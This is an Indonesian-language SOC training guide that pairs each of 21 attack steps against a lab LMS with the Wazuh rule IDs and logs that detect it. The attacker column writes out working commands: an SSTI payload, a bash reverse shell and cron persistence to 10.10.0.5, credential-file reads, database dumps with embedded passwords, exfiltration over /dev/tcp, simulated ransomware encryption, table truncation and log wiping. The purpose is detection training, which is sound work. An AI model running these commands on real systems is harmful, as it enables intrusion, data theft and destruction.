# Panduan 03: Sudut Pandang Total (Penyerang vs SOC Per Langkah)

Pemetaan berdampingan 21 langkah serangan terhadap deteksi Wazuh SIEM. Playbook lengkap penanganan insiden ada di **[02-soc.md](02-soc.md)**.

| # | Fase | Aksi & Command Penyerang | Deteksi SOC (Rule ID & Jalur Log) |
|---|---|---|---|
| 01 | 1 (Recon) | **Port Scanning (Nmap)**<br>`nmap -sV -sC 192.168.43.159` | **Rule `100100, 100101, 100109`**<br>Nginx Access Log, WAF ModSecurity (waf-audit.log) |
| 02 | 1 (Recon) | **Technology Fingerprinting (WhatWeb)**<br>`whatweb -v http://192.168.43.159` | **Rule `100103`**<br>Nginx Access Log, WAF ModSecurity (waf-audit.log) |
| 03 | 1 (Recon) | **Web Vulnerability Scanning (Nikto)**<br>`nikto -h http://192.168.43.159` | **Rule `100104`**<br>Nginx Access Log, WAF ModSecurity (waf-audit.log) |
| 04 | 1 (Recon) | **Directory Brute-Force (Gobuster)**<br>`gobuster dir -u http://192.168.43.159 -w /usr/share/wordlists/dirb/common.txt` | **Rule `100105`**<br>Nginx Access Log (31151), WAF ModSecurity (waf-audit.log) |
| 05 | 1 (Recon) | **API Endpoint Enumeration (ffuf)**<br>`ffuf -u http://192.168.43.159/api/method/lms.lms.api.FUZZ -w lms_methods.txt` | **Rule `100106, 100108, 100116`**<br>Nginx Access Log, WAF ModSecurity (waf-audit.log) |
| 06 | 1 (Recon) | **Information Disclosure (Kebocoran Endpoint API LMS)**<br>`curl -s http://192.168.43.159/api/method/lms.lms.api.get_lms_settings` | **Rule `100107`**<br>Nginx Access Log (nginx-access.log) |
| 07 | 3 (Delivery) | **Initial Access - Login Akun Mahasiswa (Kredensial Bocor)**<br>`POST http://192.168.43.159/api/method/login (adi.munawir231027@student... / Mahasiswa123!)` | **Rule `100201, 100202`**<br>Nginx Access Log (nginx-access.log) |
| 08 | 4A (BAC) | **Broken Access Control / BAC (Mass Assignment & Role Escalation)**<br>`fetch("http://192.168.43.159/api/method/lms.lms.api.update_profile_settings", {method:"POST", body:'{"settings":"{\"roles\":[\"Instructor\"]}"}'})` | **Rule `100300, 100301`**<br>WAF ModSecurity (10701 / 10702) |
| 09 | 4B (SSTI) | **Server-Side Template Injection / SSTI (Jinja2)**<br>`Payload {{7*7}} & {% set x=self._TemplateReference__context...Popen(...) %} di Laporan Akademik (Generate PDF)` | **Rule `100401, 100403`**<br>Nginx Access Log, WAF ModSecurity (934180 / 934200 / 10710) |
| 10 | 4B (RCE) | **Reverse Shell & Remote Code Execution (RCE)**<br>`bash -i >& /dev/tcp/10.10.0.5/4444 0>&1` | **Rule `100402`**<br>Auditd (teks & HEX), Bash Trap, Firewall Egress (LMS-EGRESS), Suricata (eve.json) |
| 11 | 5 (Install) | **Post-Exploitation System Enumeration (Internal Recon)**<br>`whoami; id; hostname; uname -a` | **Rule `100501`**<br>Auditd, Bash Trap (lms-bashtrap) |
| 12 | 5 (Install) | **Credential Harvesting (Pembacaan site_config.json)**<br>`cat ~/frappe-bench/sites/lms.localhost/site_config.json` | **Rule `100502`**<br>Auditd (teks, HEX, lms_cred), Bash Trap, Wazuh FIM (Syscheck) |
| 13 | 5 (Install) | **Persistence via Crontab**<br>`echo "* * * * * bash -i >& /dev/tcp/10.10.0.5/4444 0>&1" \| crontab -` | **Rule `100503`**<br>Auditd (lms_cron), Bash Trap, Wazuh FIM (Syscheck) |
| 14 | 6 (Lateral) | **MariaDB Enumeration & Credential Dump (tabUser / __Auth)**<br>`mysql -h mariadb -u _52200cc50a88a5e9 -pLpjhd1ntrNjRN28e _52200cc50a88a5e9 -e "SHOW TABLES; SELECT name, email FROM tabUser; SELECT * FROM __Auth;"` | **Rule `100601`**<br>Auditd, Bash Trap, MariaDB Audit (server_audit.log) |
| 15 | 6 (Lateral) | **Lateral Movement & Dump PostgreSQL SkyLearn (10.10.0.3)**<br>`PGPASSWORD='SkyL3arn@ppP4ss' psql -h 10.10.0.3 -U skylearn_app -d skylearn_corp -c "\dt" && pg_dump -h 10.10.0.3 -U skylearn_app skylearn_corp > /tmp/loot_skylearn_full.sql` | **Rule `100602`**<br>Auditd, Bash Trap, PostgreSQL (pglog), Suricata (eve.json) |
| 16 | 7 (Impact) | **Data Staging & Archiving di /tmp**<br>`tar czf /tmp/loot_all.tar.gz -C /tmp loot_mariadb.txt loot_skylearn_full.sql loot_mahasiswa.csv loot_nilai.csv` | **Rule `100701`**<br>Auditd, Bash Trap, Wazuh FIM (/tmp) |
| 17 | 7 (Impact) | **Simulasi Ransomware - Enkripsi Data (OpenSSL AES-256)**<br>`openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/loot_all.tar.gz -out /tmp/loot_encrypted.bin -pass pass:Str0ngP@ssw0rd2026` | **Rule `100702`**<br>Auditd (teks & HEX), Bash Trap |
| 18 | 7 (Exfil) | **Data Exfiltration (Eksfiltrasi Data Terenkripsi)**<br>`cat /tmp/loot_encrypted.bin > /dev/tcp/10.10.0.5/5555` | **Rule `100703`**<br>Auditd, Bash Trap, Firewall Egress (DPT=5555), Suricata (eve.json) |
| 19 | 7 (Impact) | **Database Destruction (TRUNCATE PostgreSQL & DELETE MariaDB)**<br>`TRUNCATE mahasiswa, nilai_akademik, dosen CASCADE; / DELETE FROM tabUser WHERE name != 'Administrator';` | **Rule `100704`**<br>Auditd, Bash Trap, PostgreSQL (pglog), MariaDB Audit (server_audit.log) |
| 20 | 7 (Impact) | **Pembuatan Ransom Note (RANSOM_NOTE.txt)**<br>`cat > /tmp/RANSOM_NOTE.txt <<'EOF' ... YOUR DATA HAS BEEN ENCRYPTED ... EOF` | **Rule `100705`**<br>Auditd, Bash Trap, Wazuh FIM (Syscheck) |
| 21 | 7 (Evasion) | **Anti-Forensics / Cover Tracks (Hapus Jejak & Log)**<br>`history -c; export HISTFILE=/dev/null; > ~/frappe-bench/logs/worker.log; rm -f /tmp/loot_*; crontab -r` | **Rule `100706`**<br>Auditd (lms_logs & rm), Bash Trap |
